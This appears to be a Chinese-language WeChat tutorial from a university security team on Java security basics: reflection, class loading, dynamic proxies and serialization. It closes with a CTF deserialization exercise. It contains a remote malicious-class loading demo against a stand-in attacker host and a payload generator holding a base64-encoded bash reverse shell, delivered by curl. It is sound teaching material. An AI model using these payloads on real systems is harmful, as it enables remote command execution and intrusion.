---
title: 【微信】初探Java安全——反射、类加载与反序列化
source: https://mp.weixin.qq.com/s/_11110UvdtThtbMTOJj3MQ
source_host: mp.weixin.qq.com
clip_date: 2026-11-29T06:29:28+08:00
trace_id: 26b1f5a6-27be-4949-8cf4-4a5266910161
content_hash: 41e13185f861d29b97d6b69aaad111c00acc9084eb9ce9568685e42f10fd22ee
status: synced
tags:
  - 微信
series: null
feed_source: 公众号聚合·Doonsec
ai_summary: null
ai_summary_style: null
images_status:
  total: 1
  succeeded: 1
  failed_urls: []
notion_page_id: 42675244-d011-8148-bf8f-f9f502cb89fa
ioc: null
---

**HnuSec** *2026年11月26日 21:59*

## Java 运行基础

## 01JVM 与字节码

Java的口号是"一次编译，到处运行"。与 PHP 这种解释执行的脚本语言不同，Java 代码先由编译器 `javac` 编译成 **字节码** （`.class` 文件），再由 **JVM（Java 虚拟机）** 加载并执行：

```
javacHello.java# 生成 Hello.class
javaHello# JVM 加载 Hello.class 并执行 main 方法
```

对安全的意义有两点：

-   攻击载荷最终也是 `.class` 字节码。只要能想办法让目标 JVM **加载我们构造的类**，就能执行任意代码。
    
-   `.class` 文件 **可以被反编译** （如用 `jd-gui` 、 `javap -c` ），做 Java 代码审计时经常直接 **审 jar 包反编译出来的源码**。
    

## 02类与对象

Java 是纯面向对象语言，一切代码都写在 **类（class）** 里。类比 PHP： `class` 定义模板， `new` 出对象，方法、字段的概念几乎一样：

```typescript
public classUser {
public String name;  // 字段（成员变量）

publicUser(Stringname) {  // 构造方法
this.name = name;
    }

publicvoidsayHello() {  // 方法
        System.out.println("hi, "+this.name);
    }

publicstaticvoidmain(String[] args) {
        User u =newUser("ctf");  // new 出对象
        u.sayHello();
    }
}
```

需要记住的区别：Java是强类型语言，每个变量都要声明类型；方法的访问权限由 `public / private / protected` 控制，但如后文所述， **反射可以无视这些权限**，这正是很多漏洞利用的基础

**此外，一份** `.java` **源码可以写多个类，但编译后通常是每个类各有一个** `.class` **文件**

## 03包(全限定类名)与 classpath

类多了以后用 **包（package）** 组织，包名对应目录结构。比如声明过 `package com.example;` 的User类编译后放在 `com/example/` 目录下，全限定类名是 `com.example.User` 。

> `package com.example;`放在java源码的声明(开头)部分中，表示 **这个 Java 类属于** `com.example` **包**。包用于组织类，也能区分同名的类
> 
> **文件路径不能代替** `package` **声明**。即使你把上面的源码放在 `com/example/Main.java` ，只要文件中没有 `package com.example;`，java源码中的类名仍然是 类名本身，不是 com.example.类名

JVM 找类靠 **classpath** （类路径），运行时用 `-cp` 指定：

```
java -cp .:lib/commons-collections.jar Main
```

这条命令的意思是： **运行** `Main` **类，并告诉 Java 到哪里找它和它用到的类**

```
java-cp.:lib/commons-collections.jarMain
│││└─要运行的类，Java会找它的main() 方法
││└─一个依赖JAR
│└─当前目录
└─classpath（类搜索路径）
```

`-cp` 是 `-classpath` 的缩写。这里用 `:` 把两个搜索位置隔开，这是 **Linux/macOS** 的写法。在 **Windows PowerShell** 中应改用分号

`.:lib/commons-collections.jar` 表示搜索的路径，注意这里是真实的文件路径，不是 `package` **声明关系**

假设当前目录有 `Main.class` ，而 `Main` 用到了 `commons-collections.jar` 中的类，Java 就能从这两个位置找到它们。 `Main` 写的是 **类名**，不用写成 `Main.class` ；如果它声明了包，就要写完整类名，例如 `com.example.Main`

最终它能达到 **运行** `Main` **程序，同时让程序能够使用** `commons-collections.jar` **里的类** 的作用

审计 Java Web 应用时， `WEB-INF/lib/` **下的 jar 包就是应用的 classpath 组成部分**——目标依赖了哪些第三方库（如 Commons Collections、Fastjson），决定了反序列化利用链能用什么"零件"。

> 以上命令只是叙述java找类的基本原理，实际开发中，通常可以使用以下三种方法引入外类
> 
> 1.  **直接用** `java -cp` **运行**：可以用 `*` 加载 `lib` 目录下的所有 JAR。你在 Windows 上可以写：
>     
> 
> ```
> java -cp ".;lib/*" Main
> ```
> 
> Linux/macOS 则把分隔符 `;` 换成 `:`。 `*` 只包含该目录下的 JAR，不会递归搜索子目录。
> 
> 2.  **使用 Maven 或 Gradle 的项目**：在构建文件中声明依赖，构建工具负责下载并组织它们，通常不用自己逐个写类路径。
>     
> 3.  **运行常见的 Spring Boot 可执行 JAR**：依赖通常已打包在里面，直接 `java -jar app.jar` 即可。
>     

## 反射

## 04什么是反射

正常情况下，调用一个方法需要 " 写死 " 类名和方法名，编译时就确定了。而 **反射（Reflection）** 允许程序在 **运行时** 通过字符串形式的类名、方法名来加载类、创建对象、调用方法，且可以无视方法调用所需的权限。这相当于 Java 世界里类似于 PHP 中可变函数 `$func()` 和 `eval` 的能力 —— **只要攻击者能控制反射调用的类名和方法名，就等于控制了程序执行流。**

## 05核心 API 与最小示例

反射的三板斧： `Class.forName()` 拿类对象， `getMethod()` 拿方法， `invoke()` 调用：

```java
import java.lang.reflect.Method;

public class ReflectDemo {
    public static void main(String[] args) throws Exception {
        // 1. 通过字符串类名获取 Class 对象
        Class<?> clazz = Class.forName("java.lang.Runtime");

        // 2. 获取方法对象：方法名 + 参数类型列表
        Method m = clazz.getMethod("exec", String.class);

        // 3. 调用方法：invoke(实例, 参数)
        //    Runtime.getRuntime() 返回 Runtime 单例，作为 exec 的调用者
        Object rt = clazz.getMethod("getRuntime").invoke(null);
        m.invoke(rt, "id");   // 等价于 Runtime.getRuntime().exec("id")
    }
}
```

这里 `invoke(rt, "id")` 有点抽象，我们再来学习一下 `invoke()`

`invoke` 的意思是： **通过反射，真正调用一个已经找到的方法**

```
Method m = clazz.getMethod("exec", String.class);
```

这一行只是拿到一个代表 `exec(String)` 的 `Method` 对象， **还没有执行** `exec` 。调用发生在：

```
m.invoke(rt, "id");
```

可以把它读成 **在 rt 这个对象上，调用 m 代表的方法，传入参数 "id"**，即

```
方法.invoke(对象, "参数");
```

而前一处调用的 `Object rt = clazz.getMethod("getRuntime").invoke(null);`

由于 `getRuntime()` 是 **静态方法**，不需要某个 `Runtime` 实例来调用，所以 `invoke` 的第一个位置填 `null` ；它返回的对象保存在 `rt` 中。随后 `exec()` 是 **实例方法**，所以要把 `rt` 放在 `invoke` 的第一个位置

这样，我们就等价触发了 `Runtime.getRuntime().exec("id")` ，可以发现这段逻辑有两个括号 `()` ，所以通过了两个invoke来触发。

接着编译运行，就能看到 `id` 命令的输出。CTF 里大量 Java 题目的最终一步，本质都是走到 `Runtime.exec()` 或 `ProcessBuilder` 执行命令，区别只在 "怎么走到"

需要注意的是下面几个方法:

-   `clazz.getDeclaredConstructor().newInstance()` 可以通过构造方法实例化对象；
    
-   私有方法/字段也能用反射访问：拿到 `getDeclaredMethod` 后调用 `m.setAccessible(true)` 即可绕过 `private` 检查，Java 代码审计时看到 `setAccessible` 要格外留意；
    
-   `Class.forName(name)` 除了返回 `Class` 对象，还会 **触发该类的初始化** （执行静态代码块 `static { ... }` ），这个特性在一些利用链里被直接拿来触发代码执行
    

这几点在后面还会碰到

## 类加载机制

## 06ClassLoader

JVM不会一次性加载所有类，而是在类第一次被使用时，由 **类加载器（ClassLoader）** 把 `.class` 字节码读进来。类加载是分层委派的，即类加载器不唯一：

-   `Bootstrap ClassLoader` ：加载 JDK 核心类（ `java.lang.*` 等）；
    
-   `Extension / Platform ClassLoader` ：加载扩展类；
    
-   `App ClassLoader` ：加载 classpath 上的应用类；
    
-   自定义 `ClassLoader` ：开发者可以继承 `ClassLoader` ，重写 `findClass()` ，从 **任意来源** 读取字节码并调用 `defineClass()` 把它变成一个真正的类。
    

而最后一点是安全关键： **类的来源不一定是本地文件**。

## 07URLClassLoader 加载远程类

`URLClassLoader` **是 JDK 自带的 ClassLoader**，可以从指定 URL（包括 HTTP 地址）加载类。这意味着只要目标应用存在 " 用 `URLClassLoader` 加载用户可控地址的类 " 的逻辑，攻击者就能让目标加载自己服务器上的恶意类：

攻击者先编写恶意类并编译：

```php
public class Evil {
    static {
        try {
            Runtime.getRuntime().exec("touch /tmp/pwned");
        } catch (Exception e) {}
    }
}
```

而后挂在自己的服务上

```
javac Evil.java
python3 -m http.server 8000   # 把 Evil.class 挂到 HTTP 服务上
```

目标侧的加载代码（漏洞点）形如：

```java
import java.net.URL;
import java.net.URLClassLoader;

public class LoadDemo {
    public static void main(String[] args) throws Exception {
        URL url = new URL("http://attacker:8000/");
        URLClassLoader loader = new URLClassLoader(new URL[]{url});
        // 从远程加载 Evil 类并实例化，static 代码块随之执行
        Class<?> c = loader.loadClass("Evil");
        c.newInstance();
    }
}
```

> `static {}` 是 Java 的静态初始化块（也叫静态代码块）。它是一段写在类体里、带 `static` 关键字的大括号代码，不属于任何方法，也不需要被调用， **由 JVM 在类初始化阶段自动执行**
> 
> `ClassLoader.loadClass(String)` 默认只做“加载”，不初始化类，所以此时 `static {}` 通常还没执行。
> 
> `Class.newInstance()` 会实例化对象， **而实例化前 JVM 必须完成该类的初始化**，于是 `Evil` 的 `static {}` 执行
> 
> 如果权限和网络都满足，Java 进程会调用系统 `touch` ，创建空文件 `/tmp/pwned` ，且文件属主是运行 Java 进程的用户
> 
> 此外， **静态块每个类加载器只执行一次**

远程类加载是 Java 漏洞利用的常备手段：fastjson、JNDI 注入（如 Log4Shell）等著名漏洞的最终效果，很多都归结为 " 让目标 JVM 从攻击者控制的地址加载一个类"。它和 PHP 的远程文件包含在思路上完全同构。

需要注意的是，这里要求双亲委派下父加载器没有先加载到同名 `Evil` ，否则不会走远程 URLClassLoader

## 动态代理

## 08代理对象

Java中的“代理对象”本质上是一个替目标对象办事的中间对象：调用方 **不直接访问目标对象，而是先访问代理对象**，由代理对象在 **调用目标方法前后插入额外逻辑**，或控制是否/如何调用目标对象。它属于代理模式在Java中的实现，常见于AOP、事务、权限、日志、RPC、延迟加载等场景

对象存在于内存中

```
Hello a = new HelloImpl();
```

这行代码的意思是：内存里造了一个东西，这个东西会 `say()` ，你给它起名叫 `a` 。 `a` 就是一个对象。

```
Hello b = (Hello) Proxy.newProxyInstance(...);
```

这行代码的意思是：内存里又造了一个东西，这个东西也会 `say()` ，你给它起名叫 `b` 。 `b` 也是一个对象。

`a` 和 `b` 是两个不同的东西，住在内存里两个不同的地方。 这一点必须先钉死。

那 `b` 是什么东西？它就是我们说的 **代理对象**。

### 静态代理

静态代理是 **手写代理类**，代理类和目标类通常实现同一接口

```java
interface UserService { //接口
    void save();
}

class UserServiceImpl implements UserService {
    public void save() {
        System.out.println("保存用户");
    }
}

class UserServiceProxy implements UserService {
    private final UserService target; //用法特殊，说明 target 可以指向任何实现了 UserService 接口的对象

    public UserServiceProxy(UserService target) { //同名方法，视为构造函数(构造器)，在创建对象时自动调用
        this.target = target;
    }

    public void save() {
        System.out.println("before");
        target.save();
        System.out.println("after");
    }
}
```

特点：

-   实现简单、直观。
    
-   代理类需要手动编写。
    
-   目标类多时会产生大量代理类，维护成本高。
    
-   **编译期** 就确定代理关系。
    

如果我们在构造代理对象时传递:

```
a=new UserServiceImpl
new UserServiceProxy(a)
```

则a作为实现了 UserService 接口的对象 UserServiceImpl，会传递给target， **作为代理对象真正"代理的对象"**

当调用代理对象的 `save()` 时：

`proxy.save();`

实际执行流程是：

```
调用 proxy.save()
    ↓
UserServiceProxy.save()
    ↓
打印 before
    ↓
target.save()  // 转发给真实目标对象
    ↓
UserServiceImpl.save()
    ↓
打印“保存用户”
    ↓
回到代理，打印 after
```

也就是说，代理对象并没有真正实现“保存用户”的核心业务，它只是：

1.  在调用目标前做增强；
    
2.  把调用转发给目标对象；
    
3.  在调用目标后做增强。
    

核心业务仍然由 `UserServiceImpl.save()` 完成

### 动态代理

动态代理是在 **运行时** 生成代理对象，不需要手写代理类。Java中常见两种，我们在这只学习 **JDK 动态代理**

JDK 动态代理基于接口，核心是：

-   `java.lang.reflect.Proxy`
    
-   `java.lang.reflect.InvocationHandler`
    

**JDK 动态代理只能代理接口，不能代理类**

#### Proxy.newProxyInstance方法

```
public static Object newProxyInstance(
    ClassLoader loader,
    Class<?>[] interfaces,
    InvocationHandler h
) throws IllegalArgumentException
```

位于 `java.lang.reflect.Proxy` 类中，是一个静态方法。

返回类型是 `Object` ，但实际返回的是一个实现了 `interfaces` 中所有接口的代理类实例，使用时 **通常强转成** 目标接口类型。

接着我们分开看几个参数:

**参数1：** `ClassLoader loader` **—— 类加载器**

```
target.getClass().getClassLoader()
```

JDK 需要在运行时生成一个新的代理类（通常叫 `$Proxy0` 、 `$Proxy1` 等），这个类需要由某个类加载器加载。传入的类加载器负责加载这个生成的代理类。

常见传法：

```
target.getClass().getClassLoader()   // 用目标对象的类加载器
Thread.currentThread().getContextClassLoader()  // 用线程上下文类加载器
UserService.class.getClassLoader()   // 用接口的类加载器
```

一般用 **目标对象的类加载器** 即可。如果传 `null` ，会使用 Bootstrap ClassLoader，通常不推荐。

**参数2：** `Class<?>[] interfaces` **—— 代理类要实现的接口数组**

```
target.getClass().getInterfaces()
```

指定生成的代理类需要实现哪些接口。代理类会实现数组里的所有接口，并实现这些接口中声明的所有方法。

常见传法：

```php
target.getClass().getInterfaces() // 目标类实现的所有接口
new Class[]{ UserService.class } // 显式指定接口
new Class[]{ UserService.class, Serializable.class } // 多个接口
```

注意：

-   数组里的元素必须是接口，不能是类，否则抛 `IllegalArgumentException`
    

**参数3：** `InvocationHandler h` **—— 调用处理器**

```
(proxyObj, method, args) -> { ... }
```

代理对象上每一个方法调用都会转发到这个 `InvocationHandler` 的 `invoke` 方法。

`InvocationHandler` 接口只有一个方法：

```
public interface InvocationHandler {
    Object invoke(Object proxy, Method method, Object[] args) throws Throwable;
}
```

所以这里要求 **传一个** `InvocationHandler` **实例，内部必须编辑invoke方法，决定如何处理代理对象的方法调用**

例如

```java
// 1. 创建真实目标对象
//    target 的声明类型是接口 UserService
//    实际指向 UserServiceImpl 实例
//    这就是“被代理的真实对象”
UserService target = new UserServiceImpl();
// 2. 创建动态代理对象
//    Proxy.newProxyInstance 在运行时自动生成一个代理类
//    生成的代理类实现 UserService 接口
//    返回的是 Object，所以强转成 UserService 赋给 proxy
UserService proxy = (UserService) Proxy.newProxyInstance(
    // 参数1：类加载器
    // 用 target 所属类的类加载器来加载运行时生成的代理类
    target.getClass().getClassLoader(),
    // 参数2：代理类要实现的接口数组
    // target 是 UserServiceImpl，它实现了 UserService
    // 所以这里得到 new Class[]{ UserService.class }
    // 相当于自动生成了一个类：class $Proxy0 implements UserService
    target.getClass().getInterfaces(),
    // 参数3：InvocationHandler（调用处理器）
    // 代理对象的每个方法被调用时，都会转到这个 Lambda 里执行
    // 三个参数含义：
    //   proxyObj：生成的代理对象本身（一般用不到）
    //   method  ：当前被调用的方法，比如 save
    //   args    ：方法参数数组，save() 没参数，所以是空数组
    (proxyObj, method, args) -> { //由于接口InvocationHandler是函数式接口，方法名invoke可省，这里相当于Object invoke(Object proxy, Method method, Object[] args){...}
        // 3. 前置增强：调用真实方法之前执行
        // method.getName() 得到方法名，这里是 "save"
        System.out.println("before " + method.getName());
        // 4. 调用真实目标对象的方法
        // method 是 save 方法对象
        // target 是真实对象 UserServiceImpl 实例
        // args   是空数组
        // 这行等价于：target.save();
        // 注意：这里调用的是真实对象，不是代理对象，不会死循环
        Object result = method.invoke(target, args);
        // 5. 后置增强：调用真实方法之后执行
        System.out.println("after " + method.getName());

        return result;
    }
);

// 7. 调用代理对象的 save()
//    proxy 实际是 JDK 生成的 $Proxy0 实例
//    调用 save() 会转到上面的 Lambda 里执行
//    最终输出：
//    before save
//    保存用户
//    after save
proxy.save();
```

原理简述：

1.  `Proxy.newProxyInstance` 在运行时生成一个实现指定接口的代理类，通常类似 `$Proxy0` 。
    
2.  代理类内部持有 `InvocationHandler` 。
    
3.  调用代理对象的方法时，会转发到 `InvocationHandler.invoke()` 。
    
4.  在 `invoke()` 中决定是否调用目标方法、如何增强。
    

特点：

-   JDK 自带，无需额外依赖。
    
-   只能代理接口，代理类会实现目标接口。
    
-   目标类必须至少实现一个接口。
    
-   生成代理类通常继承 `Proxy` ，所以 Java 单继承限制下不能代理类。
    

## 09java安全中的动态代理

代理就是 " 套壳"：不直接调目标对象，而是先经过一个中间层，在中间层里插入额外逻辑。Java 的 **JDK 动态代理** 可以在运行时为任意 **接口** 生成 **代理对象**， **所有对代理对象方法的调用**，都会被统一转发到一个 `InvocationHandler.invoke()` 里：

```java
import java.lang.reflect.*;

// ① 被代理的"接口"：JDK 动态代理只能代理接口，不能代理类
interface Hello {
    void say();
}

public class ProxyDemo {
    public static void main(String[] args) {
        // ② 造壳：运行时动态生成一个实现了 Hello 接口的类（约等于 $Proxy0），
        //    并创建它的实例。注意：这里没有 new 任何 Hello 的实现类。
        Hello proxy = (Hello) Proxy.newProxyInstance(
            // 参数1：类加载器 —— 决定这个动态生成的壳由谁来加载
            ProxyDemo.class.getClassLoader(),

            // 参数2：接口数组 —— 决定壳"长什么样"，即壳要实现哪些接口。
            // 壳上会有这些接口里的全部方法，但方法体全是"转发"。
            new Class<?>[]{Hello.class},

            // 参数3：中间层 —— 壳里所有方法调用，统一交给这个 handler 处理
            // 这里new看起来像 new 接口，但花括号 { ... } 的存在说明它不是普通实例化，而是匿名内部类
            // 所以这里new的是“一个实现了该接口的匿名类”的实例，只是类名被省略了
            new InvocationHandler() { 
                @Override
                // 这是"总开关"：壳上任何方法被调用，都会进到这里
                // 参数 proxy ：壳本身（$Proxy0 实例）。注意它和外层变量 proxy 同名，
                //              内层会遮蔽外层；它不是"目标对象"，别搞混。
                // 参数 method：被调用的那个方法，比如 say() 对应的 Method 对象
                // 参数 args  ：调用时传的实参，say() 无参所以是 null
                public Object invoke(Object proxy, Method method, Object[] args) { //这里的方法名invoke就没有省略
                    // ③ 中间层里插入的额外逻辑：真实场景可以是日志、权限、事务、计时……
                    // 这里只打印方法名，用来证明"调用确实被截住了"
                    System.out.println("拦截到方法调用: " + method.getName());

                    // ④ 原版到此为止：没有去调任何目标对象，直接返回 null。
                    // say() 是 void，返回值被忽略，所以 null 合法。
                    // 这就是"空壳"——壳里没装东西。
                    return null;
                }
            }
        );

        // ⑤ 调用壳上的 say()。实际执行链：
        // proxy.say() -> $Proxy0.say() -> invoke(proxy, sayMethod, null)
        // -> 打印 "拦截到方法调用: say"
        // 真正执行的不是 say 的业务逻辑，而是 invoke 里的代码。
        proxy.say();
    }
}
```

可以看到：调用 `proxy.say()` 时，真正执行的是我们写的 `invoke()` 。方法调用就被 " 劫持 " 了。

## 10它在反序列化链里的作用

为什么讲这个？因为 Java 反序列化利用链（Gadget Chain）里，动态代理是常用的"转接头"。一条链的起点往往是"反序列化时自动调用了某个对象的某个方法"，而终点是命令执行，中间需要若干类接力传递调用。动态代理可以把 **任意接口方法调用** 转发到 `InvocationHandler.invoke()` ，于是链的作者会找一个"自身可序列化、且 `invoke()` 里会继续调别的危险方法"的Handler类（经典如 Commons Collections 链里的 `AnnotationInvocationHandler` ），用代理对象把链的各环节串起来。

读链的工具（如 ysoserial）生成的 payload 里经常能看到代理类（ `$Proxy0` 之类）的身影，到那时你只需记得： **代理对象收到任何方法调用，都会进它 Handler 的** `invoke()` 。

> `$Proxy0` 是 JDK 动态代理在运行时自动生成的代理类名，它继承 `Proxy` 、实现指定接口，内部持有 `InvocationHandler` ，接口方法都转发到 `invoke`
> 
> 也就是Proxy.newProxyInstance的一种返回类名

## 序列化机制

## 11Serializable 与 ObjectOutputStream

Java 原生序列化：类实现 `java.io.Serializable` 接口（空接口，仅作标记）后，对象就能被 `ObjectOutputStream.writeObject()` 转成字节流，再由 `ObjectInputStream.readObject()` 还原

这便点出了序列化和反序列化的函数-- `ObjectOutputStream.writeObject()` 和 `ObjectInputStream.readObject()` ，用到了两个新的类 `ObjectOut(In)putStream`

### ObjectOut(In)putStream类

以 `ObjectOutputStream` 为例，这是一个对象输出流，我们可以利用如下代码，先创建 **文件字节输出流** `FileOutputStream` ，将字节写到当前目录下的 `user.bin` 文件，这里需要注意的是， **文件字节输出流** 只能写字节，不能写对象，所以需要外层的 **对象输出流**

```
ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("user.bin"));
```

这时用 `new ObjectOutputStream(...)` 把上面的文件流“包”一层，从而能够创建一个 **对象输出流**

看一段代码:

```java
import java.io.*;

public class User implements Serializable {
    public String name;
    public User(String name) { this.name = name; }

    public static void main(String[] args) throws Exception {
        // 序列化到文件
        ObjectOutputStream oos = new ObjectOutputStream(new FileOutputStream("user.bin"));
        oos.writeObject(new User("ctf"));
        oos.close();

        // 从文件反序列化
        ObjectInputStream ois = new ObjectInputStream(new FileInputStream("user.bin"));
        User u = (User) ois.readObject();
        System.out.println(u.name);
    }
}
```

与 PHP 的 `serialize()` 产出可读字符串不同，Java 序列化产物是 **二进制字节流**，固定以魔数 `AC ED 00 05` 开头（Base64 编码后是 `rO0AB` ，在流量或代码里看到这个特征基本可以断定是 Java 原生序列化数据）。

### readObject / writeObject 魔术方法

类可以自定义一对私有方法来介入序列化过程，地位相当于PHP的 `__wakeup()` / `__sleep()` ：

```
private void writeObject(ObjectOutputStream out) throws IOException {    // 序列化时被自动调用out.defaultWriteObject();}private void readObject(ObjectInputStream in) throws Exception {    // 反序列化时被自动调用 —— 利用链的入口通常在这里 in.defaultReadObject();}复制
```

**关键结论：反序列化一个对象时，如果它的类定义了** `readObject()` **，这个方法会被自动执行。** 只要攻击者能控制反序列化的输入， **而 classpath 上又存在某个类的** `readObject()` **里做了危险操作（或能一路调过去），就形成了反序列化漏洞**。审计 Java 代码时， `readObject(` 和 `readObject()` 的调用点是第一优先级搜索目标。

### transient 关键字(不参与反序列化)

被 `transient` 修饰的字段 **不参与序列化**：

```typescript
public classUserimplementsSerializable {
public String name;
public transient String password;   // 不会被写入字节流
}
```

反序列化还原后， `password` 是类型的默认值（对象为 `null` ，数字为 `0` ）。在利用链构造中这也是常客：有些字段类型本身不可序列化，作者会用 `transient` 跳过去，再在 `readObject()` 里手工重建。

> 如何理解?
> 
> 序列化时， `ObjectOutputStream` 只处理非 `transient` 、非 `static` 的实例字段。 `password` 直接被跳过。
> 
> 反序列化时， `ObjectInputStream` 根据字节流里的字段重建对象。字节流里没有 `password` 的数据，所以这个字段不会被赋任何序列化值。
> 
> ```
> User u = (User) ois.readObject();
> System.out.println(u.name); // "ctf"，因为 name 被序列化了
> System.out.println(u.password);  // null，因为 password 是 transient
> ```

## 简单的源码审计

借助前面的知识，我们来看这样一段题目源码

```java
// 题目源码片段
public class Vuln {
    public static void main(String[] args) throws Exception {
        byte[] data = Base64.getDecoder().decode(args[0]);
        ObjectInputStream ois = new ObjectInputStream(new ByteArrayInputStream(data));
        ois.readObject();   // 反序列化用户可控的数据，漏洞点
    }
}

class Evil implements Serializable {
    public String cmd;
    private void readObject(ObjectInputStream in) throws Exception {
        in.defaultReadObject();
        Runtime.getRuntime().exec(cmd);   // readObject 里直接执行命令
    }
}
```

看到 `readObject()` 处理外部输入，且 classpath 里的 `Evil` 类在 `readObject()` 中执行 `this.cmd` —— 只要我们能控制 `cmd` 字段，反序列化瞬间就会触发命令执行。思路和 PHP 反序列化找 `__wakeup()` / `__destruct()` 完全一致。

由于序列化数据是二进制且包含类的结构信息，最稳的办法是用 Java 自己生成，而不是手拼字节：

```java
import java.io.*;
import java.util.Base64;

public class GenPayload {
    public static void main(String[] args) throws Exception {
        Evil e = new Evil();
        e.cmd = "bash -c {echo,YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjAuMS80NDQ0IDA+JjE=}|{base64,-d}|{bash,-i}";

        ByteArrayOutputStream baos = new ByteArrayOutputStream();
        ObjectOutputStream oos = new ObjectOutputStream(baos);
        oos.writeObject(e);
        oos.close();

        System.out.println(Base64.getEncoder().encodeToString(baos.toByteArray()));
    }
}
```

**这里的类** `ByteArrayOutputStream` **就有点像** `FileOutputStream` ， `FileOutputStream` 和 `ByteArrayOutputStream` 都是 `OutputStream` 的子类，都能被 `ObjectOutputStream` 包一层。区别只在于字节最终写到哪里

因为这段代码的目的不是存文件，而是拿到序列化后的字节，再转成 Base64 字符串打印出来。

如果用 `FileOutputStream` ，字节在文件里，还得再读出来；用 `ByteArrayOutputStream` ，字节就在内存里，可以直接取

注意最后读(获取)字节的时候， **用的是** `baos.toByteArray()` ，也就是 `ByteArrayOutputStream` 对象

这是因为字节最终存在 `baos` 内部，而不是存在 `oos` 里。 `ObjectOutputStream` 只负责“把对象变成字节并推给底层流”，它不提供“把已写入的字节读出来”的 API。谁持有数据，就从谁那里取。

> `ObjectOutputStream` 的职责是输出，它的 API 是：
> 
> ```
> writeObject(Object obj)
> write(int b)
> write(byte[] b)
> flush()
> close()
> ```
> 
> 没有任何方法叫 `toByteArray()` 、 `getBytes()` 之类。它写出去的字节已经交给底层流了，自己不再保留一份供你读取。
> 
> `ObjectOutputStream` 是“只写不读”的流。要读回字节，得从它写入的那个底层流里取。

注意：生成 payload 的类名、包名、字段必须和题目环境一致，否则反序列化时找不到类会抛异常。

最后我们把输出的 Base64 字符串（开头应为 `rO0AB` ）发给接口：

```
java GenPayload > payload.txt
curl "http://target/vuln" --data-urlencode "data=$(cat payload.txt)"
```

目标反序列化 → 自动进入 `Evil.readObject()` → `exec(cmd)` 执行，拿到反弹 shell，读 flag 收工

> 真实比赛中题目很少直接把 `exec` 写在 `readObject` 里，而是依赖第三方库中一串类的接力（Gadget Chain），用 ysoserial 等工具生成 —— 但无论链多长， **入口永远是** `readObject()` **，原理永远离不开本章讲的反射、类加载、动态代理这几块积木**。后续的 Java 反序列化章节会专门讲链的构造，本章打的地基到这里就够用了。

## 😊写在最后

**💡加入我们**

HnuSec 团队始终秉持着 **技术共享、团队协作、共同进步** 的理念，欢迎热爱网络安全、渴望挑战自我的小伙伴加入我们。

无论你是初学者还是老手，只要你对安全充满热情，这里都会有你的舞台。💡

**欢迎加入 HnuSec，一起成长、一起突破！** 🚀

安全声明

本文档仅用于网络安全学习和研究目的。文档中的所有代码示例和漏洞利用技术仅应在合法授权的测试环境中使用。请勿将这些技术用于任何非法活动。使用者需对自己的行为承担全部法律责任。
